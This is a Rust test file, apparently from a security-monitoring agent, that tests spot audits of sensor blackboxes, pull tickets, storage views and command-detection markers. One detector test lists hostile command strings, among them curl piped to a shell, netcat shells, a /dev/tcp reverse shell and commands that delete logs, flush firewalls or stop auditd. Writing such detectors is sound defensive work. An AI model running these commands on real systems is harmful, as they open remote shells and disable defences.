    assert_eq!(err.code(), "manager_store_failure", "the audit row's insert failed");
    assert_eq!(pulls(&a), 0, "the pull row rolled back with the audit row");
    assert!(!inbox.path().join(format!("{a}.json")).exists(), "no ticket");
    let audits: i64 = s.conn().query_row("SELECT count(*) FROM agent_blackbox_audits", [], |r| r.get(0)).unwrap();
    assert_eq!(audits, 1);
    // The sensor is not left busy: the next audit of it goes through.
    enqueue_spot_audit_with_rng(s.conn(), &req, &Target::Device(a.clone()), &none, NOW, &mut seeded(6)).unwrap();

    // The ticket file cannot be written: both rows stand, the ticket is published again later.
    std::fs::create_dir(inbox.path().join(format!("{b}.json"))).unwrap();
    let err = enqueue_spot_audit_with_rng(s.conn(), &req, &Target::Device(b.clone()), &none, NOW, &mut seeded(7)).unwrap_err();
    assert_eq!(err.code(), "pull_inbox_write");
    let (audit_id, status, pull_id): (String, String, String) = s
        .conn()
        .query_row("SELECT audit_id, status, pull_id FROM agent_blackbox_audits WHERE device=?1", [&b], |r| {
            Ok((r.get(0)?, r.get(1)?, r.get(2)?))
        })
        .unwrap();
    assert_eq!(status, "pending");
    let state: String =
        s.conn().query_row("SELECT state FROM agent_blackbox_pulls WHERE pull_id=?1", [&pull_id], |r| r.get(0)).unwrap();
    assert_eq!(state, "pending");
    assert!(audit_recorded_on(s.conn(), DAY).unwrap(), "it counts as the day's audit");
    std::fs::remove_dir(inbox.path().join(format!("{b}.json"))).unwrap();
    assert!(crate::blackbox_pull::publish_pending(s.conn(), inbox.path(), NOW + 1).unwrap() >= 1);
    let ticket: PullTicket = serde_json::from_slice(&std::fs::read(inbox.path().join(format!("{b}.json"))).unwrap()).unwrap();
    assert_eq!((ticket.request.case_id, ticket.request.pull_id), (audit_id, pull_id));
}

/// A heartbeat whose box's newest record is at `t`.
fn heartbeat_at(s: &Store, device: &str, q: i64, t: i64, at_ms: i64) {
    s.put(device, "health", &health(q, 110, 400, "recording", "retain_until_clear").replace("1796900000000", &t.to_string()), at_ms);
}

#[test]
fn m1_copies_are_the_audited_sensors_complete_and_verified_and_the_chain_is_whole() {
    let inbox = private_dir();
    let (a, b) = (dev(0xe1), dev(0xe2));
    // Device scoping: another sensor's copy naming this pull is not this pull's copy.
    let s = Store::new();
    let started = audited(&s, inbox.path(), &a);
    s.put(&a, "pull", &copy(&started.pull_id, 1, "net", "retain_only", r#"{"kind":"net_conn_new"}"#), NOW + 30_000);
    s.put(&b, "pull", &copy(&started.pull_id, 2, "audit", "retain_only", r#"{"executable":{"path":"/tmp/x"}}"#), NOW + 30_001);
    reconcile_results(s.conn(), None, NOW + 30_500).unwrap();
    let copies = pulled_copies(s.conn(), &started.pull_id, &a, None).unwrap();
    assert_eq!(copies.iter().map(|c| c.event_id.as_str()).collect::<Vec<_>>(), ["evt-o1"]);
    s.put(&a, "blackbox", &result(&started.pull_id, "completed", 1), NOW + 31_000);
    assert!(settle(&s, NOW + 45_000).is_empty(), "the other sensor's copy is not scanned");

    // Fewer copies than shipped.
    let s = Store::new();
    let started = audited(&s, inbox.path(), &a);
    s.put(&a, "pull", &copy(&started.pull_id, 1, "net", "retain_only", r#"{"kind":"net_conn_new"}"#), NOW + 30_000);
    s.put(&a, "blackbox", &result(&started.pull_id, "completed", 3), NOW + 31_000);
    let alerts = settle(&s, NOW + 45_000);
    assert_eq!((alerts[0].status.as_str(), alerts[0].rules.as_slice()), ("anomaly", ["copies_incomplete".to_owned()].as_slice()));

    // A copy the sensor could not verify.
    let s = Store::new();
    let started = audited(&s, inbox.path(), &a);
    let unverified = copy(&started.pull_id, 1, "net", "retain_only", r#"{"kind":"net_conn_new"}"#)
        .replace(r#""original_verified":true"#, r#""original_verified":false"#);
    s.put(&a, "pull", &unverified, NOW + 30_000);
    s.put(&a, "blackbox", &result(&started.pull_id, "completed", 1), NOW + 31_000);
    let alerts = settle(&s, NOW + 45_000);
    assert_eq!(alerts[0].rules, ["copy_unverified"]);
    assert!(!alerts[0].chain_ok);

    // Nothing shipped while the box kept recording inside the window.
    let s = Store::new();
    let started = audited(&s, inbox.path(), &a);
    heartbeat_at(&s, &a, 13, NOW - 100_000, NOW + 20_000);
    s.put(&a, "blackbox", &result(&started.pull_id, "completed", 0), NOW + 31_000);
    let alerts = settle(&s, NOW + 45_000);
    assert_eq!(alerts[0].rules, ["shipped_empty_with_activity"]);
    // ... but nothing shipped from a box with nothing new in the window is clean.
    let s = Store::new();
    let started = audited(&s, inbox.path(), &a);
    heartbeat_at(&s, &a, 13, NOW - 1_900_000, NOW + 20_000);
    s.put(&a, "blackbox", &result(&started.pull_id, "completed", 0), NOW + 31_000);
    assert!(settle(&s, NOW + 45_000).is_empty());

    // A flood of checkpoints: flagged, and a step back past the first 256 is still seen.
    let s = Store::new();
    ensure_side_tables(s.conn()).unwrap();
    let put_cp = |seq: i64, at: i64| {
        s.conn()
            .execute(
                "INSERT INTO agent_blackbox_checkpoints(device, received_ms, record_id, box_epoch, seq, head, used_mib, cap_mib, \
                 segments, state, mode) VALUES(?1,?2,0,'ep-1',?3,'h',1,10,1,'recording','keep')",
                params![a, at, seq],
            )
            .unwrap();
    };
    put_cp(1, NOW - 2_000_000);
    for i in 0..300 {
        put_cp(10 + i, NOW - 1_000_000 + i);
    }
    put_cp(5, NOW + 1_000);
    let window = PullWindow {
        pull_id: "pull-x".into(),
        device: a.clone(),
        from_ms: NOW - 1_800_000,
        to_ms: NOW,
        settled_ms: NOW + 2_000,
        shipped_records: 0,
        copies_found: 0,
        copies_unverified: 0,
    };
    let chain = verify_audit_chain(s.conn(), &window).unwrap();
    assert!(!chain.ok);
    assert_eq!(chain.problems, ["checkpoints_truncated", "seq_regression"]);

    // A copy calling itself an alert still goes through the hunt rules.
    let out = scan_copies(&[pulled(1, "audit", "alert", r#"{"executable":{"path":"/dev/shm/.x"}}"#)]);
    assert_eq!(out.alert_routed, 1);
    assert_eq!(out.findings.iter().map(|f| f.detail.as_str()).collect::<Vec<_>>(), ["exec_from:/dev/shm/.x"]);
}

#[test]
fn m2_the_storage_view_opens_a_stopped_store_immutable_and_creates_no_side_file() {
    let dir = private_dir();
    crate::agent_feed::open_as_version_one(dir.path()).unwrap();
    let db = open_rw(&DbPath::new(dir.path().join(crate::agent_feed::EVIDENCE_DB)).unwrap(), &OpenOptions::rust_owned()).unwrap();
    let s = Store { _dir: private_dir(), db, seq: std::cell::Cell::new(0) };
    let a = dev(0xf1);
    s.heartbeat(&a, 3, 100, 400, "recording", NOW - 1_000);
    let Store { db, .. } = s;
    db.close().unwrap();
    let listing = |p: &Path| {
        let mut names: Vec<String> = std::fs::read_dir(p).unwrap().map(|e| e.unwrap().file_name().to_string_lossy().into_owned()).collect();
        names.sort();
        names
    };
    let before = listing(dir.path());
    assert!(!before.iter().any(|n| n.ends_with("-wal") || n.ends_with("-shm")), "stopped: {before:?}");
    std::fs::set_permissions(dir.path(), std::fs::Permissions::from_mode(0o500)).unwrap();
    let view = read_storage_view(dir.path(), &BTreeMap::new());
    let after = listing(dir.path());
    std::fs::set_permissions(dir.path(), std::fs::Permissions::from_mode(0o700)).unwrap();
    let view = view.unwrap();
    assert_eq!(after, before, "no -wal, -shm or anything else made");
    assert_eq!((view.sensors.len(), view.sensors[0].device.as_str(), view.last_audit), (1, a.as_str(), None));

    // A store without agent_records: an empty view, not an error.
    let bare = private_dir();
    let conn = Connection::open(bare.path().join(crate::agent_feed::EVIDENCE_DB)).unwrap();
    conn.execute_batch("CREATE TABLE other(x)").unwrap();
    drop(conn);
    let view = read_storage_view(bare.path(), &BTreeMap::new()).unwrap();
    assert!(view.sensors.is_empty() && view.last_audit.is_none());
    assert_eq!(read_storage_view(private_dir().path(), &BTreeMap::new()).unwrap_err().code(), "agent_evidence_missing");
}

#[test]
fn m3_spot_audit_arguments_are_checked_before_the_store_is_touched() {
    use std::os::unix::ffi::OsStrExt;
    for good in ["/srv/inbox", "/a"] {
        assert!(crate::blackbox_pull::plain_abs_dir(Path::new(good)), "{good}");
    }
    for bad in ["/srv/./inbox", "/srv/inbox/.", "/srv//inbox", "/srv/inbox/", "/", "", "srv/inbox", "/srv/../inbox", "/srv/.."] {
        assert!(!crate::blackbox_pull::plain_abs_dir(Path::new(bad)), "{bad}");
    }
    assert!(!crate::blackbox_pull::plain_abs_dir(Path::new(std::ffi::OsStr::from_bytes(b"/srv/in\0box"))));
    assert!(!crate::blackbox_pull::plain_abs_dir(&PathBuf::from(format!("/{}", "a".repeat(4096)))));

    let s = Store::new();
    let state = s._dir.path().to_path_buf();
    s.heartbeat(&dev(0x11), 1, 10, 100, "recording", NOW - 1_000);
    let db_file = state.join(crate::agent_feed::EVIDENCE_DB);
    let snapshot = || {
        let mut files: Vec<(String, Vec<u8>)> = std::fs::read_dir(&state)
            .unwrap()
            .map(|e| {
                let e = e.unwrap();
                (e.file_name().to_string_lossy().into_owned(), std::fs::read(e.path()).unwrap_or_default())
            })
            .collect();
        files.sort();
        files
    };
    let before = snapshot();
    let inbox = private_dir();
    let ok = request(inbox.path());
    let cases: Vec<(SpotAuditRequest, Target, &str)> = vec![
        (SpotAuditRequest { inbox_dir: "/srv/./inbox".into(), ..ok.clone() }, Target::Random, "pull_inbox_dir"),
        (SpotAuditRequest { inbox_dir: "/srv/inbox/.".into(), ..ok.clone() }, Target::Random, "pull_inbox_dir"),
        (SpotAuditRequest { inbox_dir: "/srv//inbox".into(), ..ok.clone() }, Target::Random, "pull_inbox_dir"),
        (SpotAuditRequest { inbox_dir: state.clone(), ..ok.clone() }, Target::Random, "pull_inbox_in_state"),
        (SpotAuditRequest { inbox_dir: state.join("inbox"), ..ok.clone() }, Target::Random, "pull_inbox_in_state"),
        (SpotAuditRequest { inbox_dir: state.parent().unwrap().to_path_buf(), ..ok.clone() }, Target::Random, "pull_inbox_in_state"),
        (SpotAuditRequest { max_records: 0, ..ok.clone() }, Target::Random, "spot_audit_bounds"),
        (SpotAuditRequest { max_records: MAX_PULL_RECORDS + 1, ..ok.clone() }, Target::Random, "spot_audit_bounds"),
        (SpotAuditRequest { max_bytes: MIN_PULL_BYTES - 1, ..ok.clone() }, Target::Random, "spot_audit_bounds"),
        (SpotAuditRequest { window_ms: 59_999, ..ok.clone() }, Target::Random, "spot_audit_bounds"),
        (SpotAuditRequest { ttl_ms: 86_400_001, ..ok.clone() }, Target::Random, "spot_audit_bounds"),
        (SpotAuditRequest { cooldown_ms: -1, ..ok.clone() }, Target::Random, "spot_audit_bounds"),
        (SpotAuditRequest { sources: vec!["health".into()], ..ok.clone() }, Target::Random, "spot_audit_bounds"),
        (ok.clone(), Target::Device("AB".repeat(32)), "invalid_device_id"),
        (ok.clone(), Target::Device(format!("{} ", dev(1))), "invalid_device_id"),
    ];
    for (req, target, code) in cases {
        let err = cli_spot_audit(&state, &req, &target, &BTreeMap::new(), NOW).unwrap_err();
        assert_eq!(err.code(), code, "{req:?} {target:?}");
    }
    assert_eq!(snapshot(), before, "the store and the state directory are untouched");
    assert!(std::fs::read_dir(inbox.path()).unwrap().next().is_none(), "no ticket");
    assert_eq!(table_count(s.conn()), 0);
    assert!(db_file.exists());
    // With good arguments the audit is queued.
    let started = cli_spot_audit(&state, &ok, &Target::Device(dev(0x11)), &BTreeMap::new(), NOW).unwrap();
    assert!(started.ticket_path.exists());
}

#[test]
fn m4_the_health_record_stays_under_its_cap_at_64_sensors() {
    use spud_proto::types::Timestamp;
    let root = private_dir();
    let state = root.path().join("state");
    std::fs::create_dir(&state).unwrap();
    std::fs::set_permissions(&state, std::fs::Permissions::from_mode(0o700)).unwrap();
    let export = root.path().join("export.jsonl");
    std::fs::write(&export, b"").unwrap();
    let at = |ms: i64| Timestamp::from_secs_f64(ms as f64 / 1000.0).unwrap();
    let input: crate::agent_feed::AgentInput =
        toml::from_str(&format!("path={export:?}\nack={:?}", root.path().join("ack"))).unwrap();
    let mut feed = crate::agent_feed::AgentFeed::open(&input, &state, at(NOW)).unwrap();
    let side = Connection::open(state.join(crate::agent_feed::EVIDENCE_DB)).unwrap();
    let put = |device: &str, seq: i64, source: &str, body: &str, ms: i64| {
        let blob = EventRecord {
            source: source.into(),
            boot_id: None,
            cursor: None,
            observed_ms: ms,
            received_ms: ms,
            truncated: false,
            gap: false,
            body: value(body),
        }
        .canonical_bytes(spud_wire::limits::MAX_EVENT_BYTES)
        .unwrap();
        side.execute(
            "INSERT INTO agent_records(device,epoch,seq,source,record,digest,stored) VALUES(?1,1,?2,?3,?4,'00',?5)",
            params![device, seq, source, blob, ms as f64 / 1000.0],
        )
        .unwrap();
    };
    // No sensor reports a box: none of the Wave 26A members.
    for i in 0..64u8 {
        put(&dev(i + 1), 1, "health", r#"{"source":"health","data":{"fault_latched":false}}"#, NOW - 5_000);
    }
    feed.poll(at(NOW));
    let quiet = feed.health(at(NOW)).unwrap();
    for key in ["blackbox_storage", "blackbox_storage_summary", "last_blackbox_audit", "blackbox_storage_error"] {
        assert!(quiet.get(key).is_none(), "{key}");
    }
    // 64 sensors, each with the longest values a box block can carry.
    let long = "x".repeat(80);
    for i in 0..64u8 {
        let body = health(9_000_000_000_000_000_000, i64::MAX, i64::MAX, &long, &long).replace("ep-1", &"e".repeat(200));
        put(&dev(i + 1), 2, "health", &body, NOW - 1_000 - i64::from(i));
    }
    feed.poll(at(NOW + 61_000));
    let h = feed.health(at(NOW + 61_000)).unwrap();
    let whole = serde_json::to_string(&h).unwrap();
    let storage = serde_json::to_string(&h["blackbox_storage"]).unwrap();
    let summary = serde_json::to_string(&h["blackbox_storage_summary"]).unwrap();
    assert!(whole.len() <= 65_536, "{}", whole.len());
    assert!(storage.len() + summary.len() <= 8 * 1024, "{} + {}", storage.len(), summary.len());
    assert_eq!(h["blackbox_storage"].as_array().unwrap().len(), MAX_HEALTH_STORAGE_ROWS);
    assert_eq!(
        (h["blackbox_storage_summary"]["sensors"].as_u64(), h["blackbox_storage_summary"]["omitted"].as_u64()),
        (Some(64), Some(48))
    );
    assert!(h["blackbox_storage"][0].get("label").is_none(), "the label is in agent_devices");
}

#[test]
fn l1_one_pull_inbox_and_none_into_a_trigger_that_is_off() {
    let parse = |extra: &str| -> Result<()> {
        toml::from_str::<crate::agent_feed::AgentInput>(&format!("path = \"/x/export.jsonl\"\nack = \"/y/ack.json\"\n{extra}"))
            .map_err(|_| Error::new("toml"))
            .and_then(|i| i.validate())
    };
    let both = |a: &str, q: &str| {
        format!("[auto_pull]\nenabled = true\npull_inbox_dir = \"{a}\"\n[quiet_day_audit]\nenabled = true\npull_inbox_dir = \"{q}\"\n")
    };
    assert_eq!(parse(&both("/srv/a", "/srv/b")).unwrap_err().code(), "feed_agents_inbox_mismatch");
    parse(&both("/srv/a", "/srv/a")).unwrap();
    parse("[quiet_day_audit]\npull_inbox_dir = \"/srv/b\"\n").unwrap();

    // A pending pull whose ticket file is gone is not published into an automatic-pull inbox
    // that is off.
    use spud_proto::types::Timestamp;
    let root = private_dir();
    let state = root.path().join("state");
    std::fs::create_dir(&state).unwrap();
    std::fs::set_permissions(&state, std::fs::Permissions::from_mode(0o700)).unwrap();
    let (off_inbox, used_inbox) = (root.path().join("off"), root.path().join("used"));
    for d in [&off_inbox, &used_inbox] {
        std::fs::create_dir(d).unwrap();
        std::fs::set_permissions(d, std::fs::Permissions::from_mode(0o700)).unwrap();
    }
    let export = root.path().join("export.jsonl");
    std::fs::write(&export, b"").unwrap();
    let at = |ms: i64| Timestamp::from_secs_f64(ms as f64 / 1000.0).unwrap();
    let input: crate::agent_feed::AgentInput = toml::from_str(&format!(
        "path={export:?}\nack={:?}\n[auto_pull]\nenabled = false\npull_inbox_dir = {off_inbox:?}\n",
        root.path().join("ack")
    ))
    .unwrap();
    drop(crate::agent_feed::AgentFeed::open(&input, &state, at(NOW)).unwrap());
    let side = Connection::open(state.join(crate::agent_feed::EVIDENCE_DB)).unwrap();
    let a = dev(0x77);
    let started =
        enqueue_spot_audit_with_rng(&side, &request(&used_inbox), &Target::Device(a.clone()), &BTreeMap::new(), NOW, &mut seeded(4))
            .unwrap();
    std::fs::remove_file(&started.ticket_path).unwrap();
    drop(side);
    let mut feed = crate::agent_feed::AgentFeed::open(&input, &state, at(NOW)).unwrap();
    feed.poll(at(NOW + 1_000));
    assert!(!off_inbox.join(format!("{a}.json")).exists(), "an inbox that is off gets no ticket");
}

#[test]
fn l2_markers_ignore_spacing_paths_and_option_order() {
    let exec = |t: &str| exec_marker(&t.to_ascii_lowercase());
    let defense = |t: &str| defense_marker(&t.to_ascii_lowercase());
    for (text, want) in [
        ("curl -fsSL http://198.51.100.7/a | /bin/sh", "pipe_to_shell"),
        ("curl -s http://x/a |  sh", "pipe_to_shell"),
        ("wget -qO- http://x/a|sudo bash -s", "pipe_to_shell"),
        ("bash -c 'curl http://x/a | bash'", "pipe_to_shell"),
        ("nc -l -p 4444 -e /bin/sh", "netcat_exec"),
        ("/usr/bin/ncat -lvp 4444 --sh-exec bash", "netcat_exec"),
        ("nc.traditional -lnvpe /bin/bash 4444", "netcat_exec"),
        ("echo aGk= | base64 -w0 -d > /tmp/y", "base64_decode"),
        ("base64 --decode payload", "base64_decode"),
        ("chmod 755 /tmp/x", "chmod_tmp"),
        ("chmod u+x /dev/shm/.y", "chmod_tmp"),
        ("/bin/chmod -R a=rwx /var/tmp/z", "chmod_tmp"),
        ("bash -i >& /dev/tcp/198.51.100.7/4444 0>&1", "dev_tcp"),
    ] {
        assert_eq!(exec(text), Some(want), "{text}");
    }
    for text in ["curl -o f http://x/a | grep sh", "chmod 644 /tmp/x", "chmod +x /usr/local/bin/x", "base64 -w0 f", "nc -zv host 22", "echo curl; sh x.sh"] {
        assert_eq!(exec(text), None, "{text}");
    }
    for (text, want) in [
        ("rm -fr /var/log", "logs_removed"),
        ("rm -r -f /var/log/", "logs_removed"),
        ("sudo rm --recursive /var/log/journal", "logs_removed"),
        ("shred -u /var/log/auth.log", "logs_removed"),
        ("iptables -t nat -F", "firewall_flushed"),
        ("/usr/sbin/ip6tables --flush", "firewall_flushed"),
        ("systemctl   stop    auditd", "auditd_stopped"),
        ("sudo /usr/sbin/setenforce 0", "selinux_permissive"),
        ("bash -c \"auditctl -D\"", "audit_rules_deleted"),
    ] {
        assert_eq!(defense(text), Some(want), "{text}");
    }
    for text in ["rm -f /var/log/app.log", "iptables -L -n", "systemctl status auditd"] {
        assert_eq!(defense(text), None, "{text}");
    }
}

#[test]
fn l2_a_row_dated_ahead_hides_no_cooldown() {
    let s = Store::new();
    let inbox = private_dir();
    let a = dev(0x81);
    s.heartbeat(&a, 1, 10, 100, "recording", NOW - 1_000);
    let req = request(inbox.path());
    let started = enqueue_spot_audit_with_rng(s.conn(), &req, &Target::Device(a.clone()), &BTreeMap::new(), NOW - 10, &mut seeded(2)).unwrap();
    s.conn().execute("UPDATE agent_blackbox_pulls SET state='completed' WHERE pull_id=?1", [&started.pull_id]).unwrap();
    let eligible = |at: i64| eligible_sensors(s.conn(), &BTreeMap::new(), 86_400_000, 3_600_000, at).unwrap().len();
    assert_eq!(eligible(NOW), 0, "cooling");
    // A clock jump dated an audit and a pull ten hours ahead.
    s.conn()
        .execute(
            "INSERT INTO agent_blackbox_audits(audit_id, pull_id, device, trigger_kind, utc_day, status, created_ms, completed_ms) \
             VALUES('audit-future','pull-future',?1,'manual_device',?2,'clean',?3,?3)",
            params![a, DAY, NOW + 36_000_000],
        )
        .unwrap();
    s.conn()
        .execute(
            "INSERT INTO agent_blackbox_pulls(pull_id, device, case_id, from_ms, to_ms, sources, max_records, max_bytes, state, \
             created_ms, updated_ms) VALUES('pull-future2',?1,'c',0,1,'net',1,65536,'completed',?2,?2)",
            params![a, NOW + 36_000_000],
        )
        .unwrap();
    assert_eq!(eligible(NOW), 0, "the earlier pull still cools");
    assert_eq!(eligible(NOW + 3_600_000), 1, "past the cooldown of the real one");
}

#[test]
fn l2_reports_that_are_not_heartbeats_do_not_starve_the_heartbeat() {
    let s = Store::new();
    let (b, c) = (dev(0x91), dev(0x92));
    let seal = r#"{"source":"blackbox","data":{"kind":"blackbox_seal","box_epoch":"ep","chain_head":"h","through_segment":1}}"#;
    // A heartbeat on its own on the control lane, then four newer reports that are not.
    s.put(
        &b,
        "blackbox",
        r#"{"source":"blackbox","data":{"kind":"blackbox_heartbeat","bb":{"e":"ep-b","q":3,"h":"h","st":"recording","m":"keep","mb":10,"cap":100,"sg":1}}}"#,
        NOW - 50_000,
    );
    // A health heartbeat, then many newer reports that are not.
    s.heartbeat(&c, 4, 20, 100, "recording", NOW - 60_000);
    for i in 0..6 {
        s.put(&b, "blackbox", seal, NOW - 40_000 + i);
        s.put(&c, "blackbox", seal, NOW - 40_000 + i);
    }
    let rows = blackbox_storage_snapshot(s.conn(), &BTreeMap::new()).unwrap();
    let by: BTreeMap<&str, &BlackboxStorageRow> = rows.iter().map(|r| (r.device.as_str(), r)).collect();
    assert_eq!((by[b.as_str()].seq, by[b.as_str()].fill_percent), (3, 10));
    assert_eq!((by[c.as_str()].seq, by[c.as_str()].fill_percent), (4, 20));
}

#[test]
fn r2_1_e4_split_heartbeats_are_neither_starved_nor_shadowed_by_health_rows() {
    let s = Store::new();
    let (e4_only, transitioned) = (dev(0x93), dev(0x94));
    let plain_health = r#"{"source":"health","data":{"kind":"health","state":"ok"}}"#;
    // Six E4 split turns: health without bb paired with blackbox_heartbeat carrying bb.
    for i in 0..6i64 {
        let t = NOW - 60_000 + i * 5_000;
        s.put(&e4_only, "health", plain_health, t);
        let bb = format!(
            r#"{{"source":"blackbox","data":{{"kind":"blackbox_heartbeat","bb":{{"e":"ep-e4","q":{},"h":"h","st":"recording","m":"keep","mb":{},"cap":100,"sg":1}}}}}}"#,
            i + 1,
            10 + i * 5
        );
        s.put(&e4_only, "blackbox", &bb, t + 1);
    }
    // Transition from older health-with-bb (fill 10%) to newer E4 split blackbox_heartbeat (fill 95%).
    s.heartbeat(&transitioned, 2, 10, 100, "recording", NOW - 90_000);
    s.put(&transitioned, "health", plain_health, NOW - 10_000);
    s.put(
        &transitioned,
        "blackbox",
        r#"{"source":"blackbox","data":{"kind":"blackbox_heartbeat","bb":{"e":"ep-t","q":9,"h":"h","st":"clear_wanted","m":"keep","mb":95,"cap":100,"sg":4}}}"#,
        NOW - 9_900,
    );
    let rows = blackbox_storage_snapshot(s.conn(), &BTreeMap::new()).unwrap();
    let by: BTreeMap<&str, &BlackboxStorageRow> = rows.iter().map(|r| (r.device.as_str(), r)).collect();
    assert_eq!((by[e4_only.as_str()].seq, by[e4_only.as_str()].fill_percent), (6, 35));
    assert_eq!((by[transitioned.as_str()].seq, by[transitioned.as_str()].fill_percent, by[transitioned.as_str()].state.as_str()), (9, 95, "clear_wanted"));
}

#[test]
fn r2_2_bytes_field_rejects_short_invalid_and_unpadded_base64() {
    let bf = |raw: &str| serde_json::from_str::<Value>(&format!(
        r#"{{"bytes":1,"encoding":"base64","sha256":"0","truncated":false,"value":"{raw}"}}"#
    )).unwrap();
    assert!(bytes_field_text(&bf("!")).is_none());
    assert!(bytes_field_text(&bf("bad")).is_none());
    assert!(bytes_field_text(&bf("===")).is_none());
    assert!(bytes_field_text(&bf("AAAA!")).is_none());
    assert!(bytes_field_text(&bf("Y3VybA")).is_none());
    assert_eq!(bytes_field_text(&bf("Y3VybA==")).as_deref(), Some("curl"));
}

#[test]
fn r2_3_marker_separator_and_sticky_chmod_edge_cases() {
    // 4-digit sticky-bit non-exec mode (1644) must not false-match on leading sticky bit 1.
    assert!(!grants_exec("1644"));
    assert!(!grants_exec("2640"));
    assert!(!grants_exec("4644"));
    assert!(grants_exec("1755"));
    assert!(grants_exec("0750"));
    assert!(exec_marker("chmod 1644 /tmp/notes.txt").is_none());
    assert_eq!(exec_marker("chmod 1755 /tmp/dropper"), Some("chmod_tmp"));
    // `;` followed by `|` must not skip 2 bytes as if it were `||`.
    let cmds = commands("echo ok;|sh");
    assert_eq!(cmds.len(), 2);
}

/// L2 and M3: a random pick's receipt says how many sensors it was made from and the site's name
/// for the one picked; a device named by hand carries its name too, and no count.
#[test]
fn a_started_audit_carries_the_site_s_name_and_the_count_it_was_picked_from() {
    let s = Store::new();
    let inbox = private_dir();
    let (a, b) = (dev(0xa1), dev(0xb2));
    s.heartbeat(&a, 1, 10, 100, "recording", NOW - 60_000);
    s.heartbeat(&b, 1, 10, 100, "recording", NOW - 60_000);
    let name = |n: &str| DeviceName { agent_id: "001".into(), name: n.into(), protected: false, address: None, role: None, held: None };
    let names = BTreeMap::from([(a.clone(), name("web01")), (b.clone(), name("app02"))]);
    let started = enqueue_spot_audit(s.conn(), &request(inbox.path()), &Target::Random, &names, NOW).unwrap();
    assert_eq!(started.eligible, 2);
    let expected = if started.device == a { "web01" } else { "app02" };
    assert_eq!(started.label.as_deref(), Some(expected));
    // The printed receipt of the verb is as before: neither is in it.
    let printed = serde_json::to_value(&started).unwrap();
    assert!(printed.get("label").is_none() && printed.get("eligible").is_none(), "{printed}");
    let by_hand = enqueue_spot_audit(s.conn(), &request(inbox.path()), &Target::Device(dev(0xc3)), &names, NOW).unwrap();
    assert_eq!((by_hand.label, by_hand.eligible), (None, 0));
}
